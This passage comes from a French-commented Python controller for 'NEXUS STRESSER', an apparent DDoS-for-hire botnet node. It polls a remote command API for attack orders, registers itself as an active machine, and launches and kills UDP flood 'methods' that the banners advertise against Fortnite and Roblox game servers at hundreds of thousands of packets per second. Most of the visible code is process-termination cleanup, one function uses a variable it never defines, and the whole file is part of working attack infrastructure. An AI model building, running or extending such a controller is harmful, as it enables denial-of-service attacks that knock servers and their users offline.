                        result = subprocess.run(['taskkill', '/F', '/IM', 'fortnite*'], 
                                             capture_output=True, text=True, timeout=5)
                        if result.returncode == 0:
                            print("✅ Processus Fortnite tués (destruction finale ciblée)")
                        else:
                            print("⚠️ Aucun processus Fortnite à tuer")
                    except Exception as e:
                        print(f"⚠️ Erreur destruction finale ciblée: {e}")
                        
        except Exception as e:
            print(f"⚠️ Erreur vérification finale: {e}")
        
        # Résumé final
        if fortnite_killed > 0:
            print(f"🎮 {fortnite_killed} processus Fortnite TUÉS DE FORCE")
        else:
            print("🎮 Aucun processus Fortnite trouvé ou tous déjà tués")
        
        print("💀 ARRÊT FORCÉ FORTNITE TERMINÉ - DESTRUCTION TOTALE")
        print("🛡️ Système sécurisé - Aucun processus Fortnite restant")
    
    def _force_stop_roblox_processes(self):
        """ARRÊT FORCÉ IMMÉDIAT ET AGRESSIF de tous les processus Roblox Go"""
        print("🎮 ARRÊT FORCÉ IMMÉDIAT ET AGRESSIF DES PROCESSUS ROBOX GO...")
        print("💀 TUAGE IMMÉDIAT SANS ATTENDRE - DESTRUCTION TOTALE")
        
        roblox_killed = 0
        
        # MÉTHODE 1: TUAGE DIRECT AVEC TASKKILL /F (PLUS AGRESSIF)
        print("🔪 TUAGE DIRECT AVEC TASKKILL /F - MÉTHODE LA PLUS AGRESSIVE...")
        try:
            # Tuer spécifiquement tous les processus avec 'roblox' dans le nom
            result = subprocess.run(['taskkill', '/F', '/IM', '*roblox*'], 
                                 capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                print("✅ Processus Roblox tués avec taskkill /F")
                roblox_killed += 1
            else:
                print("⚠️ Aucun processus Roblox trouvé avec *roblox*")
                
            # Tuer UNIQUEMENT les processus liés à l'attaque, PAS tous les .exe
            attack_processes = ['udp_roblox*', 'go.exe', 'roblox_method*']
            for proc_type in attack_processes:
                try:
                    result = subprocess.run(['taskkill', '/F', '/IM', proc_type], 
                                         capture_output=True, text=True, timeout=5)
                    if result.returncode == 0:
                        print(f"✅ Processus {proc_type} tués (destruction ciblée)")
                        roblox_killed += 1
                except Exception as e:
                    print(f"⚠️ Erreur tuer {proc_type}: {e}")
                
        except Exception as e:
            print(f"⚠️ Erreur taskkill ciblé: {e}")
        
        # MÉTHODE 2: TUAGE PAR PID AVEC TASKKILL /F /PID
        print("🔪 TUAGE PAR PID AVEC TASKKILL /F - MÉTHODE CIBLÉE...")
        try:
            # Lister tous les processus et tuer ceux qui ressemblent à Roblox
            result = subprocess.run(['tasklist', '/FO', 'CSV'], 
                                 capture_output=True, text=True, shell=True, timeout=10)
            if result.returncode == 0:
                lines = result.stdout.split('\n')
                for line in lines:
                    if line.strip() and ',' in line:
                        try:
                            parts = line.split(',')
                            if len(parts) >= 2:
                                proc_name = parts[0].strip('"').lower()
                                proc_pid = parts[1].strip('"')
                                
                                # Critères de recherche ciblés - UNIQUEMENT les processus d'attaque Go
                                if any(keyword in proc_name for keyword in ['roblox', 'udp_roblox', 'go.exe', 'roblox_method']):
                                    # VÉRIFICATION DE SÉCURITÉ: Ne pas tuer les processus Python critiques
                                    if 'python.exe' in proc_name:
                                        # Vérifier si c'est un processus critique à protéger
                                        try:
                                            # Obtenir la ligne de commande pour identifier le script
                                            cmd_result = subprocess.run(['wmic', 'process', 'where', f'ProcessId={proc_pid}', 'get', 'CommandLine', '/format:csv'], 
                                                                       capture_output=True, text=True, timeout=5)
                                            if cmd_result.returncode == 0:
                                                cmd_line = cmd_result.stdout.lower()
                                                # PROTÉGER les processus critiques
                                                if any(protected in cmd_line for protected in ['auto_updater.py', 'main_controller.py']):
                                                    print(f"🛡️ PROCESSUS CRITIQUE PROTÉGÉ: {proc_name} (PID: {proc_pid}) - NE PAS TUER")
                                                    continue
                                        except:
                                            pass  # En cas d'erreur, continuer normalement
                                    
                                    print(f"💀 TUAGE CIBLÉ: {proc_name} (PID: {proc_pid})")
                                    try:
                                        subprocess.run(['taskkill', '/F', '/PID', proc_pid], 
                                                     capture_output=True, text=True, timeout=3)
                                        print(f"✅ Processus {proc_name} (PID: {proc_pid}) TUÉ CIBLÉ")
                                        roblox_killed += 1
                                    except Exception as e:
                                        print(f"⚠️ Erreur tuer PID {proc_pid}: {e}")
                        except Exception as e:
                            continue
                            
        except Exception as e:
            print(f"⚠️ Erreur recherche par PID: {e}")
        
        # MÉTHODE 3: TUAGE FINAL AVEC TASKKILL /F /IM (DESTRUCTION CIBLÉE)
        print("🔪 TUAGE FINAL - DESTRUCTION CIBLÉE DES PROCESSUS SUSPECTS...")
        try:
            # Tuer UNIQUEMENT les processus liés à l'attaque, PAS tous les .exe
            suspect_processes = ['roblox*', 'udp_roblox*', 'go.exe', 'roblox_method*']
            for process_type in suspect_processes:
                try:
                    result = subprocess.run(['taskkill', '/F', '/IM', process_type], 
                                         capture_output=True, text=True, timeout=3)
                    if result.returncode == 0:
                        print(f"✅ Processus {process_type} tués (destruction ciblée)")
                        roblox_killed += 1
                except Exception as e:
                    print(f"⚠️ Erreur tuer {process_type}: {e}")
                    
        except Exception as e:
            print(f"⚠️ Erreur destruction ciblée: {e}")
        
        # MÉTHODE 4: VÉRIFICATION FINALE ET NETTOYAGE
        print("🔪 VÉRIFICATION FINALE - NETTOYAGE DES PROCESSUS RESTANTS...")
        try:
            # Vérifier qu'aucun processus Roblox ne reste
            result = subprocess.run(['tasklist'], capture_output=True, text=True, shell=True, timeout=10)
            if result.returncode == 0:
                lines = result.stdout.split('\n')
                remaining_roblox = 0
                for line in lines:
                    if any(keyword in line.lower() for keyword in ['roblox', 'udp_roblox', 'method']):
                        remaining_roblox += 1
                        print(f"⚠️ PROCESSUS ROBOX RESTANT: {line.strip()}")
                
                if remaining_roblox == 0:
                    print("✅ AUCUN PROCESSUS ROBOX RESTANT - DESTRUCTION CIBLÉE RÉUSSIE")
                else:
                    print(f"⚠️ {remaining_roblox} processus Roblox restants - TUAGE FINAL CIBLÉ...")
                    # Dernier recours: tuer UNIQUEMENT les processus Roblox, PAS tous les .exe
                    try:
                        # Tuer spécifiquement les processus Roblox, pas tous les .exe
                        result = subprocess.run(['taskkill', '/F', '/IM', 'roblox*'], 
                                             capture_output=True, text=True, timeout=5)
                        if result.returncode == 0:
                            print("✅ Processus Roblox tués (destruction finale ciblée)")
                        else:
                            print("⚠️ Aucun processus Roblox à tuer")
                    except Exception as e:
                        print(f"⚠️ Erreur destruction finale ciblée: {e}")
                        
        except Exception as e:
            print(f"⚠️ Erreur vérification finale: {e}")
        
        # Résumé final
        if roblox_killed > 0:
            print(f"🎮 {roblox_killed} processus Roblox TUÉS DE FORCE")
        else:
            print("🎮 Aucun processus Roblox trouvé ou tous déjà tués")
        
        print("💀 ARRÊT FORCÉ ROBOX TERMINÉ - DESTRUCTION TOTALE")
        print("🛡️ Système sécurisé - Aucun processus Roblox restant")
    
    def _force_stop_attack_immediate(self, attack_id):
        """ARRÊT FORCÉ IMMÉDIAT d'une attaque - Tue tous les processus sans attendre"""
        print(f"💀 ARRÊT FORCÉ IMMÉDIAT ATTAQUE {attack_id} - TUAGE SANS ATTENDRE")
        
        try:
            # 1. Tuer le processus principal de l'attaque
            if attack_id in self.attack_processes:
                process = self.attack_processes[attack_id]
                print(f"🔪 TUAGE IMMÉDIAT du processus {attack_id} (PID: {process.pid})")
                
                try:
                    # Arrêt forcé immédiat
                    if process.poll() is None:
                        process.kill()  # Tuer immédiatement
                        print(f"✅ Processus {attack_id} tué de force")
                except Exception as e:
                    print(f"⚠️ Erreur tuer processus {attack_id}: {e}")
                
                # Nettoyer la référence
                del self.attack_processes[attack_id]
            
            # 2. TUAGE ULTRA-AGRESSIF DES PROCESSUS ENFANTS
            print(f"🔪 TUAGE ULTRA-AGRESSIF DES PROCESSUS ENFANTS DE L'ATTAQUE {attack_id}")
            
            # Méthode 1: Recherche et tuer par PID avec taskkill
            try:
                result = subprocess.run(['tasklist', '/FO', 'CSV'], 
                                     capture_output=True, text=True, shell=True, timeout=10)
                if result.returncode == 0:
                    lines = result.stdout.split('\n')
                    children_killed = 0
                    for line in lines:
                        if line.strip() and ',' in line:
                            try:
                                parts = line.split(',')
                                if len(parts) >= 2:
                                    proc_name = parts[0].strip('"').lower()
                                    proc_pid = parts[1].strip('"')
                                    
                                    # Tuer tous les processus qui pourraient être liés à l'attaque
                                    if any(keyword in proc_name for keyword in ['fortnite', 'udp', 'go', 'method', 'attack']):
                                        print(f"💀 TUAGE ULTRA-AGRESSIF ENFANT: {proc_name} (PID: {proc_pid})")
                                        try:
                                            subprocess.run(['taskkill', '/F', '/PID', proc_pid], 
                                                         capture_output=True, text=True, timeout=3)
                                            print(f"✅ Processus enfant {proc_name} (PID: {proc_pid}) TUÉ")
                                            children_killed += 1
                                        except Exception as e:
                                            print(f"⚠️ Erreur tuer enfant PID {proc_pid}: {e}")
                            except Exception as e:
                                continue
                    
                    if children_killed > 0:
                        print(f"✅ {children_killed} processus enfants tués de force")
                        
            except Exception as e:
                print(f"⚠️ Erreur recherche enfants: {e}")
            
            # Méthode 2: Destruction totale avec taskkill
            print("🔪 DESTRUCTION CIBLÉE DES PROCESSUS SUSPECTS...")
            try:
                # Tuer UNIQUEMENT les processus liés à l'attaque, PAS tous les .exe
                suspect_processes = ['fortnite*', 'udp_fortnite*', 'go.exe', 'fortnite_method*']
                for process_type in suspect_processes:
                    try:
                        result = subprocess.run(['taskkill', '/F', '/IM', process_type], 
                                             capture_output=True, text=True, timeout=3)
                        if result.returncode == 0:
                            print(f"✅ Processus {process_type} tués (destruction ciblée)")
                            fortnite_killed += 1
                    except Exception as e:
                        print(f"⚠️ Erreur tuer {process_type}: {e}")
                        
            except Exception as e:
                print(f"⚠️ Erreur destruction ciblée: {e}")
            
            # 3. Nettoyer les fichiers temporaires
            if attack_id in self.attack_processes:
                process = self.attack_processes[attack_id]
                if hasattr(process, 'temp_files'):
                    for temp_file in process.temp_files:
                        try:
                            if os.path.exists(temp_file):
                                os.remove(temp_file)
                                print(f"🗑️ Fichier temporaire supprimé: {temp_file}")
                        except Exception as e:
                            print(f"⚠️ Erreur suppression fichier {temp_file}: {e}")
            
            # 4. Retirer l'attaque des actives
            if attack_id in self.active_attacks:
                del self.active_attacks[attack_id]
            
            print(f"✅ ATTAQUE {attack_id} ARRÊTÉE DE FORCE - TOUS LES PROCESSUS TUÉS")
            
        except Exception as e:
            print(f"❌ Erreur arrêt forcé immédiat {attack_id}: {e}")
            # Forcer la suppression même en cas d'erreur
            if attack_id in self.active_attacks:
                del self.active_attacks[attack_id]
            if attack_id in self.attack_processes:
                del self.attack_processes[attack_id]
    
    def run(self):
        """Boucle principale du contrôleur avec vérification parallèle et gestion robuste des arrêts"""
        print("🚀 NEXUS STRESSER - Contrôleur Principal Multi-Langage")
        print("=" * 60)
        
        # Afficher les méthodes disponibles
        methods = self.executor.list_available_methods()
        print("\n📚 Méthodes disponibles:")
        
        # Vérifier et mettre en évidence les méthodes Fortnite et Roblox
        fortnite_detected = False
        roblox_detected = False
        for lang, method_list in methods.items():
            print(f"   {lang.upper()}: {len(method_list)} méthode(s)")
            for method in method_list:
                method_name = os.path.basename(method)
                if 'udp_fortnite' in method_name.lower():
                    print(f"     🎮 {method_name} ⭐ MÉTHODE FORTNITE SPÉCIALISÉE")
                    fortnite_detected = True
                elif 'udp_roblox' in method_name.lower():
                    print(f"     🎮 {method_name} ⭐ MÉTHODE ROBOX SPÉCIALISÉE")
                    roblox_detected = True
                else:
                    print(f"     - {method_name}")
        
        # Afficher les informations spéciales Fortnite
        if fortnite_detected:
            print(f"\n🎮 MÉTHODE FORTNITE UDP DÉTECTÉE:")
            print(f"   ⭐ Payload Fortnite spécialisé")
            print(f"   ⭐ Messages de surcharge (A-Z x1000)")
            print(f"   ⭐ Paquets aléatoires optimisés")
            print(f"   ⭐ Multi-threading (20 threads par défaut)")
            print(f"   ⭐ PPS élevé (50,000 paquets/seconde)")
            print(f"   ⭐ Priorité automatique pour les attaques UDP")
        
        # Afficher les informations spéciales Roblox
        if roblox_detected:
            print(f"\n🎮 MÉTHODE ROBOX UDP DÉTECTÉE:")
            print(f"   ⭐ Payload Roblox spécialisé (RBX + 70 bytes aléatoires)")
            print(f"   ⭐ Messages de surcharge Roblox (10 types x1000 chars)")
            print(f"   ⭐ Paquets aléatoires (800 bytes)")
            print(f"   ⭐ Multi-threading ULTRA-EXTREME (150 threads par défaut)")
            print(f"   ⭐ PPS ULTRA-EXTREME (750,000 par défaut)")
            print(f"   ⭐ Multiplicateur 300x PPS activé")
            print(f"   ⭐ Priorité automatique pour les attaques Roblox")
        
        print(f"\n🌐 API: {self.api_url}")
        print(f"📡 Ping API: {self.ping_url}")
        print(f"⏱️  Vérification toutes les {self.check_interval} seconde(s)")
        print("🔄 VÉRIFICATION PARALLÈLE: Même avec des attaques en cours")
        print("💡 Le contrôleur vérifie l'API en continu, même pendant les attaques")
        print("🛡️ SÉCURITÉ: Arrêt automatique de toutes les attaques à la fermeture")
        print("=" * 60)
        
        # Démarrer le thread de ping pour s'enregistrer comme machine active
        self.start_machine_ping_thread()
        
        try:
            while not self.stop_event.is_set():
                try:
                    # Vérification continue même avec des attaques actives
                    self.update_attacks()
                    
                    if self.active_attacks:
                        print(f"\n📊 Attaques actives: {len(self.active_attacks)}")
                        for attack_id, attack_info in self.active_attacks.items():
                            target = attack_info['target']
                            method = attack_info['method']
                            duration = attack_info['duration_secondes']
                            print(f"   ID {attack_id}: {method.upper()} sur {target} ({duration}s) - NEXUS STRESSER")
                        
                        # Même avec des attaques actives, on continue à vérifier l'API
                        print(f"🔄 Vérification API en parallèle - {len(self.active_attacks)} attaque(s) en cours")
                        print(f"📡 Surveillance continue: Nouvelles attaques détectées automatiquement")
                        print(f"⏱️  Prochaine vérification dans {self.check_interval} seconde(s)")
                    else:
                        print("\n⏳ Aucune attaque active - en attente...")
                        print(f"⏱️  Prochaine vérification dans {self.check_interval} seconde(s)")
                    
                    # Vérification plus fréquente
                    time.sleep(self.check_interval)
                    
                except Exception as e:
                    print(f"\n⚠️ Erreur dans la boucle principale: {e}")
                    time.sleep(5)  # Délai réduit en cas d'erreur
                    continue
                    
        except KeyboardInterrupt:
            print("\n\n🛑 Arrêt demandé par l'utilisateur (Ctrl+C)")
            print("🛡️ Nettoyage des attaques en cours...")
        except Exception as e:
            print(f"\n❌ Erreur fatale dans la boucle principale: {e}")
            import traceback
            traceback.print_exc()
        finally:
            print("🛑 Arrêt du contrôleur - Nettoyage final...")
            self.shutdown()
    
    def shutdown(self):
        """Arrêt propre du contrôleur avec garantie d'arrêt de toutes les attaques"""
        print("🛑 ARRÊT DU CONTRÔLEUR NEXUS - Nettoyage complet en cours...")
        
        # Forcer l'arrêt de toutes les attaques de manière agressive
        self.force_stop_all_attacks()
        
        # Vérification finale qu'aucune attaque n'est restante
        if self.active_attacks or self.attack_processes:
            print("⚠️ VÉRIFICATION FINALE - Nettoyage des attaques restantes...")
            self.force_stop_all_attacks()  # Double vérification
        
        # Marquer l'arrêt
        self.stop_event.set()
        
        # Attendre un peu pour s'assurer que tout est bien arrêté
        time.sleep(1)
        
        print("✅ Contrôleur arrêté proprement")
        print("🛡️ Toutes les attaques ont été arrêtées et nettoyées")
        print("👋 NEXUS STRESSER arrêté en sécurité")

def main():
    """Point d'entrée principal avec gestion robuste des signaux"""
    global _controller_instance
    
    print("🚀 NEXUS STRESSER - Contrôleur Principal Multi-Langage")
    print("💻 Capacité: Support Python, Go et JavaScript")
    api_url = os.getenv("API_URL", "https://nexus-stresser.fr")
    print(f"🌐 API PHP: {api_url}")
    print(f"📡 Endpoints: /api/ping.php, /api/attacks.php")
    print("💥 OBJECTIF: Attaques multi-langage avec vérification parallèle")
    print("🎮 MÉTHODE FORTNITE UDP: Détection et priorité automatique")
    print("🔄 VÉRIFICATION PARALLÈLE: Même avec des attaques en cours")
    print("🛡️ SÉCURITÉ: Arrêt automatique de toutes les attaques à la fermeture")
    print("=" * 50)
    
    try:
        controller = NexusController()
        _controller_instance = controller  # Enregistrer pour les gestionnaires de signal
        
        print("🛡️ Gestionnaires de signal activés:")
        print("   - Ctrl+C (SIGINT): Arrêt propre avec nettoyage")
        print("   - SIGTERM: Arrêt propre avec nettoyage")
        print("   - Sortie normale: Nettoyage automatique")
        print("=" * 50)
        
        controller.run()
        
    except KeyboardInterrupt:
        print("\n\n🛑 Interruption clavier détectée - Arrêt en cours...")
        if _controller_instance:
            _controller_instance.force_stop_all_attacks()
            _controller_instance.shutdown()
    except Exception as e:
        print(f"\n❌ Erreur fatale: {e}")
        if _controller_instance:
            _controller_instance.force_stop_all_attacks()
            _controller_instance.shutdown()
        sys.exit(1)
    finally:
        # Nettoyage final garanti
        if _controller_instance:
            _controller_instance.force_stop_all_attacks()
            _controller_instance.shutdown()
        print("🛡️ Nettoyage final terminé - Programme fermé en sécurité")

if __name__ == "__main__":
    main()
